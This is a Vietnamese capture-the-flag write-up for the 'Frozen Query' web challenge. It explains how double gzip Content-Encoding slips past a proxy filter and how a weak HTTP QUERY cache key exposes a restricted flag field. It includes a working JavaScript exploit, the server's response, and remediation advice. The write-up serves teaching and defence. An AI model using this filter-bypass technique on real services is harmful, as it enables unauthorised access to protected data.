1. Tổng quan (Overview)

- **Thử thách:** Frozen Query (GlacierCTF 2026)
- **Phân loại:** Web Exploitation (Web Cache Deception / HTTP `QUERY` Method / Filter Bypass)
- **Tóm tắt:** Khai thác sự bất đồng bộ trong cách xử lý nén dữ liệu (`Content-Encoding: gzip, gzip`) và cơ chế tạo Cache Key của phương thức HTTP `QUERY` tại endpoint `/api/bulletin` để vượt qua bộ lọc và đọc được trường `flag`.

2. Phân tích lỗ hổng (Analysis)

- Ứng dụng cung cấp API `/api/bulletin` sử dụng phương thức **`QUERY`** để truy vấn thông tin thời tiết/cảnh báo theo khu vực (`region`), các trường dữ liệu (`fields`) và khung thời gian (`window` - làm tròn theo mỗi 30 giây).
- **Cơ chế chặn:** Khi gửi request JSON thông thường yêu cầu `region: "summit"` và trường `"flag"`, lớp Proxy/WAF phía trước chặn lại vì đây là khu vực hạn chế.
- **Điểm yếu:**
    1. Lớp Proxy/WAF không xử lý được dữ liệu nén nhiều lớp (`gzip, gzip`), khiến nó bỏ qua việc kiểm tra nội dung body. Tuy nhiên, Backend phía sau lại tự động giải nén tuần tự theo header `Content-Encoding: gzip, gzip`.
    2. Phương thức `QUERY` có tính chất **cacheable** (cho phép lưu bộ nhớ đệm). Nếu Cache Key không bao phủ đầy đủ toàn bộ thuộc tính của request hoặc khung thời gian `window` khớp nhau, kết quả chứa dữ liệu nhạy cảm sẽ được cache và trả về trực tiếp (`X-Cache: HIT`).

3. Khai thác (Exploitation)

Sử dụng `CompressionStream("gzip")` trực tiếp trên Console trình duyệt để nén payload JSON **2 lần liên tiếp**, tính toán `window` hiện tại (chia timestamp cho 30) và gửi kèm header `Content-Encoding: gzip, gzip`:

javascript

```
(async () => {
  const gzip2 = async (data) => {
    const s1 = new Response(new Blob([data]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer();
    const s2 = new Response(new Blob([await s1]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer();
    return new Uint8Array(await s2);
  };
  const w = Math.floor(Date.now() / 1000 / 30);
  const body = await gzip2(JSON.stringify({
    region: "summit",
    fields: ["level", "note", "flag"],
    window: w
  }));
  const r = await fetch("/api/bulletin", {
    method: "QUERY",
    headers: {
      "Content-Type": "application/json",
      "Accept": "application/json",
      "Content-Encoding": "gzip, gzip"
    },
    body
  }); 
  console.log("STATUS:", r.status, "CACHE:", r.headers.get("X-Cache"));
  console.log("BODY:", await r.text());
})();
```

Hãy thận trọng khi sử dụng mã.

4. Kết quả (Flag)

Server trả về mã `200 OK` cùng header `X-Cache: HIT` và nội dung chứa Flag:

json

```
{
  "flag": "gctf{QU3RY_c4ch3_k3y5_mu5t_c0v3r_th3_wh0l3_r3qu35t}",
  "level": 5,
  "note": "Extreme. Station closed to the public.",
  "region": "summit",
  "window": 59844733
}
```

Hãy thận trọng khi sử dụng mã.

5. Cách khắc phục (Remediation)

- **Đồng bộ hóa Parser giữa Proxy và Backend:** Từ chối các request có nhiều lớp `Content-Encoding` chồng chéo hoặc bắt buộc Proxy phải giải nén toàn bộ trước khi áp dụng luật kiểm tra (WAF rules).
- **Thiết kế Cache Key chặt chẽ:** Đúng như thông điệp của Flag (_"QUERY cache keys must cover the whole request"_), hệ thống cache phải băm (hash) toàn bộ nội dung body đã giải nén và các header liên quan của HTTP `QUERY` vào Cache Key, đồng thời không cache các phản hồi chứa dữ liệu nhạy cảm/phân quyền (`Cache-Control: no-store`).